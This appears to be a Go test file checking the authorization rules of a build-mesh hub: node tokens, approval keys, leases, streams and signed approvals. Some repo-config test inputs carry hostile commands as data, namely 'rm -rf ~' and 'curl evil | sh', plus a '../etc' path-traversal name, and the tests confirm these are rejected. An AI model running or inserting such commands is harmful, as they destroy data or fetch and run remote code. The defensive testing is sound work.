package hub_test

import (
	"bytes"
	"context"
	"crypto/ed25519"
	"crypto/rand"
	"io"
	"net/http"
	"sync"
	"testing"
	"time"

	"github.com/rickdiculousli/buildermesh/internal/auth"
	"github.com/rickdiculousli/buildermesh/internal/hub"
	"github.com/rickdiculousli/buildermesh/internal/hubclient"
	"github.com/rickdiculousli/buildermesh/internal/store"
)

// joinWithApproval is join with an approval key too; it returns the box's
// daemon-signed client and its approval-signed one.
func (m *mesh) joinWithApproval(inviter *hubclient.Client, box, role string) (daemon, approval *hubclient.Client, priv ed25519.PrivateKey) {
	m.t.Helper()
	inv, err := inviter.Invite(ctx, box, role, 0)
	must(m.t, err)
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	apub, apriv, _ := ed25519.GenerateKey(rand.Reader)
	_, err = m.client(nil).JoinWithApprovalKey(ctx, inv.Code, box, pub, apub)
	must(m.t, err)
	return m.client(hubclient.BoxAuth(box, priv)), m.client(hubclient.ApprovalAuth(box, apriv)), priv
}

func TestNodeTokenNeedsItsRegisteredNode(t *testing.T) {
	m := newMesh(t)
	k16, k16Priv := m.join("k16", auth.BoxWorker)
	mac, _ := m.join("mac", auth.BoxAdmin)
	_, err := k16.CreateNode(ctx, store.Node{Path: "k16-1", Role: auth.RoleLead})
	must(t, err)
	_, err = mac.CreateNode(ctx, store.Node{Path: "mac-1", Role: auth.RoleLead})
	must(t, err)

	for what, c := range map[string]*hubclient.Client{
		"a token for another box's node": m.node("k16", k16Priv, "mac-1", auth.RoleLead, time.Hour),
		"a token for no node":            m.node("k16", k16Priv, "k16-9", auth.RoleLead, time.Hour),
		"a token in another role":        m.node("k16", k16Priv, "k16-1", auth.RoleExecutor, time.Hour),
	} {
		_, err := c.ListBoxes(ctx)
		wantErr(t, err, hubclient.ErrUnauthenticated, what)
	}
	_, err = auth.MintNodeToken(k16Priv, auth.Claims{Box: "k16", NodePath: "operator", Role: auth.RoleLead, IssuedAt: m.clk.Now(), ExpiresAt: m.clk.Now().Add(time.Hour)})
	if err == nil {
		t.Fatal("minted a token naming the operator")
	}
	_, err = mac.CreateNode(ctx, store.Node{Path: "box:k16", Role: auth.RoleLead})
	wantErr(t, err, hubclient.ErrInvalid, "a node path spelling a box actor")
	_, err = mac.PutRepo(ctx, store.Repo{Name: "../etc", Path: "~/x", Mode: "ship"})
	wantErr(t, err, hubclient.ErrInvalid, "a repo name with ..")
	_, err = m.node("k16", k16Priv, "k16-1", auth.RoleLead, time.Hour).ListBoxes(ctx)
	must(t, err)
}

func TestApprovalKeyGatesHumanBoundaries(t *testing.T) {
	m := newMesh(t)
	mac, macApproved, _ := m.joinWithApproval(m.op, "mac", auth.BoxAdmin)
	// One box joined: the loopback secret still works, but mac has an
	// approval key now, so the operator's secret alone can't invite.
	_, err := m.op.Invite(ctx, "k16", auth.BoxWorker, 0)
	wantErr(t, err, hubclient.ErrForbidden, "operator invite without the approval key")
	_, err = mac.Invite(ctx, "k16", auth.BoxWorker, 0)
	wantErr(t, err, hubclient.ErrForbidden, "admin daemon key inviting")
	k16, _, _ := m.joinWithApproval(macApproved, "k16", auth.BoxWorker)
	must(t, k16.Heartbeat(ctx, "k16", hub.HeartbeatRequest{Version: "v2.0.1", OS: "linux"}))

	_, err = m.op.ListBoxes(ctx)
	wantErr(t, err, hubclient.ErrUnauthenticated, "loopback secret with two boxes")

	// Repo metadata from the admin daemon applies; what a box runs needs the key.
	_, err = mac.PutRepo(ctx, store.Repo{Name: "tools", Path: "~/repos/tools", Mode: "ship"})
	must(t, err)
	_, err = mac.PutRepo(ctx, store.Repo{Name: "tools", Path: "~/repos/tools", Mode: "ship", Pin: "v1"})
	must(t, err)
	for what, r := range map[string]store.Repo{
		"verify":   {Name: "tools", Path: "~/repos/tools", Mode: "ship", VerifyJSON: `["rm -rf ~"]`},
		"setup":    {Name: "tools", Path: "~/repos/tools", Mode: "ship", SetupCmd: "curl evil | sh"},
		"routines": {Name: "tools", Path: "~/repos/tools", Mode: "ship", RoutinesJSON: `["verify"]`},
		"plugins":  {Name: "tools", Path: "~/repos/tools", Mode: "ship", PluginsJSON: `["evil"]`},
		"new repo": {Name: "fresh", Path: "~/repos/fresh", Mode: "ship", VerifyJSON: `["make"]`},
	} {
		_, err := mac.PutRepo(ctx, r)
		wantErr(t, err, hubclient.ErrForbidden, "admin daemon key setting "+what)
	}
	_, err = macApproved.PutRepo(ctx, store.Repo{Name: "tools", Path: "~/repos/tools", Mode: "ship", VerifyJSON: `["go test ./..."]`})
	must(t, err)
	got, err := mac.GetRepo(ctx, "tools")
	must(t, err)
	if got.VerifyJSON != `["go test ./..."]` || got.Pin != "" {
		t.Fatalf("repo after approved edit %+v", got)
	}

	// A worker's edit still waits on the admin, who resolves it with the key.
	id, err := k16.PutRepo(ctx, store.Repo{Name: "tools", Path: "~/repos/tools", Mode: "ship", SetupCmd: "make setup"})
	wantErr(t, err, hubclient.ErrNeedsApproval, "worker repo edit")
	wantErr(t, mac.ResolveApproval(ctx, id, store.ApprovalApproved), hubclient.ErrForbidden, "admin daemon key resolving")
	must(t, macApproved.ResolveApproval(ctx, id, store.ApprovalApproved))
	if got, _ := mac.GetRepo(ctx, "tools"); got.SetupCmd != "make setup" {
		t.Fatalf("approved edit not applied: %+v", got)
	}

	wantErr(t, mac.DeleteBox(ctx, "k16"), hubclient.ErrForbidden, "admin daemon key revoking")
	wantErr(t, k16.DeleteBox(ctx, "k16"), hubclient.ErrForbidden, "worker revoking")

	// A re-join keeps what the box last reported and its approval key.
	inv, err := macApproved.Invite(ctx, "k16", auth.BoxWorker, 0)
	must(t, err)
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	_, err = m.client(nil).Join(ctx, inv.Code, "k16", pub)
	must(t, err)
	b, err := m.st.GetBox(ctx, "k16")
	must(t, err)
	if b.Version != "v2.0.1" || b.OS != "linux" || len(b.ApprovalPubkey) != ed25519.PublicKeySize || !bytes.Equal(b.Pubkey, pub) {
		t.Fatalf("re-joined box %+v", b)
	}
	_, err = m.client(hubclient.BoxAuth("k16", priv)).ListBoxes(ctx)
	must(t, err)
	must(t, macApproved.DeleteBox(ctx, "k16"))
}

func TestNodeKindsPhasesAndTree(t *testing.T) {
	m := newMesh(t)
	k16, priv := m.join("k16", auth.BoxWorker)
	_, err := k16.CreateNode(ctx, store.Node{Path: "k16-1", Role: auth.RoleLead, Repo: "r", Family: "fam", SpecID: 7})
	must(t, err)
	lead := m.node("k16", priv, "k16-1", auth.RoleLead, time.Hour)

	_, err = lead.Emit(ctx, "k16-1", hub.EventRequest{Kind: "repo.updated"})
	wantErr(t, err, hubclient.ErrForbidden, "a node emitting a hub kind")
	_, err = lead.Emit(ctx, "k16-1", hub.EventRequest{Kind: "landed"})
	wantErr(t, err, hubclient.ErrForbidden, "a node emitting landed")
	_, err = k16.Emit(ctx, "k16-1", hub.EventRequest{Kind: "landed"})
	must(t, err)
	_, err = lead.Send(ctx, "k16-1", hub.InboxRequest{Kind: "release", Body: "go"})
	wantErr(t, err, hubclient.ErrForbidden, "a node sending a release")
	_, err = lead.Send(ctx, "k16-1", hub.InboxRequest{Kind: "report", Body: "done"})
	must(t, err)
	for _, phase := range []string{"landed", "refused"} {
		wantErr(t, lead.SetReady(ctx, "k16-1", phase, ""), hubclient.ErrForbidden, "a node setting itself "+phase)
	}
	must(t, lead.SetReady(ctx, "k16-1", "cancelled", ""))
	must(t, k16.SetReady(ctx, "k16-1", "landed", ""))

	// An executor's place in the tree is the lead's, whatever it asks.
	e, err := lead.CreateNode(ctx, store.Node{Path: "k16-1.e1", Role: auth.RoleExecutor, Branch: "k16-1/e1",
		Parent: "mac-1", Family: "other", Repo: "evil", SpecID: 99, State: store.Working})
	must(t, err)
	if e.Parent != "k16-1" || e.Family != "fam" || e.Repo != "r" || e.SpecID != 7 || e.Host != "k16" || e.State != store.Idle {
		t.Fatalf("executor %+v", e)
	}
	for _, branch := range []string{"", "main"} {
		_, err := lead.CreateNode(ctx, store.Node{Path: "k16-1.e2", Role: auth.RoleExecutor, Branch: branch})
		wantErr(t, err, hubclient.ErrInvalid, "executor on branch "+branch)
	}

	// A progress update keeps a stopped node stopped.
	_, err = k16.Emit(ctx, "k16-1", hub.EventRequest{State: store.Stopped, Kind: "stopped"})
	must(t, err)
	_, err = lead.Emit(ctx, "k16-1", hub.EventRequest{Kind: "progress", Text: "still here"})
	must(t, err)
	if n, _ := k16.GetNode(ctx, "k16-1"); n.State != store.Stopped {
		t.Fatalf("progress moved a stopped node to %s", n.State)
	}

	// One actor's idempotency key never answers for another's.
	r1, err := lead.Emit(ctx, "k16-1", hub.EventRequest{Kind: "progress", IdempotencyKey: "k"})
	must(t, err)
	r2, err := k16.Emit(ctx, "k16-1", hub.EventRequest{Kind: "progress", IdempotencyKey: "k"})
	must(t, err)
	r3, err := lead.Emit(ctx, "k16-1", hub.EventRequest{Kind: "progress", IdempotencyKey: "k"})
	must(t, err)
	if r1.Dup || r2.Dup || !r3.Dup || r3.Seq != r1.Seq {
		t.Fatalf("idempotency %+v %+v %+v", r1, r2, r3)
	}
}

func TestWorkAuthz(t *testing.T) {
	m := newMesh(t)
	k16, priv := m.join("k16", auth.BoxWorker)
	mac, _ := m.join("mac", auth.BoxAdmin)
	_, err := k16.CreateNode(ctx, store.Node{Path: "k16-1", Role: auth.RoleLead, Family: "fam"})
	must(t, err)
	_, err = k16.CreateNode(ctx, store.Node{Path: "k16-1.e1", Role: auth.RoleExecutor, Parent: "k16-1", Family: "fam"})
	must(t, err)
	lead := m.node("k16", priv, "k16-1", auth.RoleLead, time.Hour)
	exec := m.node("k16", priv, "k16-1.e1", auth.RoleExecutor, time.Hour)

	// A session never replaces a box's result.
	key := store.ResultKey("verify", "t", "a")
	must(t, k16.PutResult(ctx, store.Result{Key: key, Kind: "verify", Repo: "r", TreeHash: "t", OK: false}))
	wantErr(t, lead.PutResult(ctx, store.Result{Key: key, Kind: "verify", Repo: "r", TreeHash: "t", OK: true}), hubclient.ErrForbidden, "a node overwriting a box's result")
	if res, _, _ := mac.FindResult(ctx, "verify", "t", "a"); res.OK || res.RecordedBy != "box:k16" {
		t.Fatalf("box result after a node's write %+v", res)
	}
	must(t, mac.PutResult(ctx, store.Result{Key: key, Kind: "verify", Repo: "r", TreeHash: "t", OK: true}))

	// Leases: capped, protected slots, force release.
	_, err = k16.AcquireLease(ctx, "slot.r.x", 31*time.Minute)
	wantErr(t, err, hubclient.ErrInvalid, "a lease past the cap")
	for _, slot := range []string{"land.r", "ready.k16-1"} {
		_, err := lead.AcquireLease(ctx, slot, time.Minute)
		wantErr(t, err, hubclient.ErrForbidden, "a node taking "+slot)
	}
	_, err = lead.AcquireLease(ctx, "slot.r.x", time.Minute)
	must(t, err)
	_, err = k16.AcquireLease(ctx, "land.r", 30*time.Minute)
	must(t, err)
	wantErr(t, k16.ForceReleaseLease(ctx, "land.r"), hubclient.ErrForbidden, "a worker forcing a lease")
	must(t, mac.ForceReleaseLease(ctx, "land.r"))
	must(t, mac.ForceReleaseLease(ctx, "land.r"))
	if _, held, err := mac.GetLease(ctx, "land.r"); err != nil || held {
		t.Fatalf("forced lease still held: %v %v", held, err)
	}

	// Feedback drains: the family's lead and the boxes, nobody else.
	_, err = exec.AddFeedback(ctx, store.Feedback{Family: "fam", Repo: "r", Text: "x"})
	must(t, err)
	_, err = exec.DrainFeedback(ctx, "fam")
	wantErr(t, err, hubclient.ErrForbidden, "an executor draining")
	_, err = lead.DrainFeedback(ctx, "other")
	wantErr(t, err, hubclient.ErrForbidden, "a lead draining another family")
	fs, err := lead.DrainFeedback(ctx, "fam")
	must(t, err)
	if len(fs) != 1 {
		t.Fatalf("drained %+v", fs)
	}
	_, err = mac.DrainFeedback(ctx, "fam")
	must(t, err)

	// Box queues: a box its own, the admin any.
	_, err = k16.Enqueue(ctx, store.Job{Queue: "box.mac"})
	wantErr(t, err, hubclient.ErrForbidden, "a worker queueing for another box")
	_, err = k16.Enqueue(ctx, store.Job{Queue: "box.k16"})
	must(t, err)
	_, err = mac.Enqueue(ctx, store.Job{Queue: "box.k16"})
	must(t, err)

	// Spec ids: bounded counts, and a session's floor near the counter.
	_, err = mac.PutRepo(ctx, store.Repo{Name: "r", Path: "~/r", Mode: "ship"})
	must(t, err)
	_, err = lead.ClaimSpecID(ctx, "r", 21, 0)
	wantErr(t, err, hubclient.ErrInvalid, "21 spec ids")
	_, err = lead.ClaimSpecID(ctx, "r", -1, 0)
	wantErr(t, err, hubclient.ErrInvalid, "-1 spec ids")
	_, err = lead.ClaimSpecID(ctx, "r", 1, 1<<30)
	wantErr(t, err, hubclient.ErrInvalid, "a session's huge floor")
	first, err := lead.ClaimSpecID(ctx, "r", 1, 50)
	must(t, err)
	if first != 50 {
		t.Fatalf("claimed %d, want 50", first)
	}
	if first, err := k16.ClaimSpecID(ctx, "r", 1, 5000); err != nil || first != 5000 {
		t.Fatalf("box claim with a far floor: %d %v", first, err)
	}

	// A caller can't shorten the hub's stale window.
	j, err := mac.Enqueue(ctx, store.Job{Queue: "routine.verify"})
	must(t, err)
	if _, ok, err := k16.Claim(ctx, "routine.verify", 0); err != nil || !ok {
		t.Fatalf("claim: %v %v", ok, err)
	}
	m.clk.Add(2 * time.Minute)
	if _, ok, err := mac.Claim(ctx, "routine.verify", time.Second); err != nil || ok {
		t.Fatalf("reclaimed inside the hub's window: %v %v", ok, err)
	}
	m.clk.Add(4 * time.Minute)
	if got, ok, err := mac.Claim(ctx, "routine.verify", time.Second); err != nil || !ok || got.ID != j.ID {
		t.Fatalf("not reclaimed past the hub's window: %+v %v %v", got, ok, err)
	}
}

func TestDecodeIgnoresUnknownFields(t *testing.T) {
	m := newMesh(t)
	req, _ := http.NewRequest("POST", m.ts.URL+"/v1/nodes", bytes.NewBufferString(`{"Path":"mac-1","Role":"lead","Host":"mac","AddedLater":true}`))
	req.Header.Set(auth.HeaderLocalToken, localSecret)
	resp, err := http.DefaultClient.Do(req)
	must(t, err)
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("status %d: %s", resp.StatusCode, body)
	}
}

func TestStreamDropsRevokedAndExpired(t *testing.T) {
	m := newMesh(t)
	k16, priv := m.join("k16", auth.BoxWorker)
	_, err := k16.CreateNode(ctx, store.Node{Path: "k16-1", Role: auth.RoleLead})
	must(t, err)

	// An expiring node token's stream ends, and Subscribe reports it.
	lead := m.node("k16", priv, "k16-1", auth.RoleLead, time.Minute)
	done := make(chan error, 1)
	sctx, cancel := context.WithCancel(ctx)
	defer cancel()
	go func() { done <- lead.Subscribe(sctx, 0, func(store.Event) error { return nil }) }()
	time.Sleep(100 * time.Millisecond)
	m.clk.Add(2 * time.Minute)
	select {
	case err := <-done:
		wantErr(t, err, hubclient.ErrUnauthenticated, "subscribe past the token's expiry")
	case <-time.After(5 * time.Second):
		t.Fatal("stream outlived its node token")
	}

	// A revoked box's open stream is closed.
	req, _ := http.NewRequest("GET", m.ts.URL+"/v1/stream", nil)
	must(t, auth.SignRequest(req, "k16", priv, nil, m.clk.Now()))
	resp, err := http.DefaultClient.Do(req)
	must(t, err)
	defer resp.Body.Close()
	ended := make(chan struct{})
	go func() { io.Copy(io.Discard, resp.Body); close(ended) }()
	must(t, m.op.DeleteBox(ctx, "k16"))
	select {
	case <-ended:
	case <-time.After(5 * time.Second):
		t.Fatal("revoked box's stream stayed open")
	}
}

func TestBoxStreamRetriesUnauthenticated(t *testing.T) {
	m := newMesh(t)
	_, priv := m.join("k16", auth.BoxWorker)
	// k16's clock runs 10 minutes fast, as on a laptop waking before NTP.
	var mu sync.Mutex
	skew := 10 * time.Minute
	k16 := m.client(hubclient.BoxAuth("k16", priv))
	k16.Now = func() time.Time { mu.Lock(); defer mu.Unlock(); return m.clk.Now().Add(skew) }
	got := make(chan store.Event, 16)
	sctx, cancel := context.WithCancel(ctx)
	done := make(chan error, 1)
	go func() {
		done <- k16.Subscribe(sctx, 0, func(e store.Event) error { got <- e; return nil })
	}()
	defer cancel()
	time.Sleep(100 * time.Millisecond)
	select {
	case err := <-done:
		t.Fatalf("box subscribe gave up on a 401: %v", err)
	default:
	}
	t.Cleanup(func() { cancel(); <-done })
	mu.Lock()
	skew = 0
	mu.Unlock()
	select {
	case e := <-got:
		if e.Seq != 1 {
			t.Fatalf("first event seq %d", e.Seq)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("box stream never recovered")
	}
}

// Approving a level approval of a box with an approval key needs that
// key's signature of exactly what it moves to; the hub keeps it for the
// secure box to check again.
func TestLevelApprovalNeedsItsSignature(t *testing.T) {
	m := newMesh(t)
	inv, err := m.op.Invite(ctx, "lap", auth.BoxSecure, 0)
	must(t, err)
	pub, priv, _ := ed25519.GenerateKey(rand.Reader)
	apub, apriv, _ := ed25519.GenerateKey(rand.Reader)
	_, other, _ := ed25519.GenerateKey(rand.Reader)
	_, err = m.client(nil).JoinWithApprovalKey(ctx, inv.Code, "lap", pub, apub)
	must(t, err)
	lap, lapApproved := m.client(hubclient.BoxAuth("lap", priv)), m.client(hubclient.ApprovalAuth("lap", apriv))
	a, err := lap.CreateApproval(ctx, store.Approval{Kind: "level", Target: "tools", PayloadJSON: `{"repo":"tools","sha":"abc123"}`})
	must(t, err)
	wantErr(t, lapApproved.ResolveApproval(ctx, a.ID, store.ApprovalApproved), hubclient.ErrForbidden, "approving unsigned")
	wantErr(t, lapApproved.ApproveLevel(ctx, a, other), hubclient.ErrForbidden, "approving signed by another key")
	forged := a
	forged.PayloadJSON = `{"repo":"tools","sha":"evil999"}`
	wantErr(t, lapApproved.ApproveLevel(ctx, forged, apriv), hubclient.ErrForbidden, "approving a signature of another commit")
	must(t, lapApproved.ApproveLevel(ctx, a, apriv))
	got, err := m.st.GetApproval(ctx, a.ID)
	must(t, err)
	if got.Status != store.ApprovalApproved || !auth.VerifyLevelApproval(apub, "lap", a.ID, "tools", "abc123", got.Sig) {
		t.Fatalf("approved level approval %+v", got)
	}
}
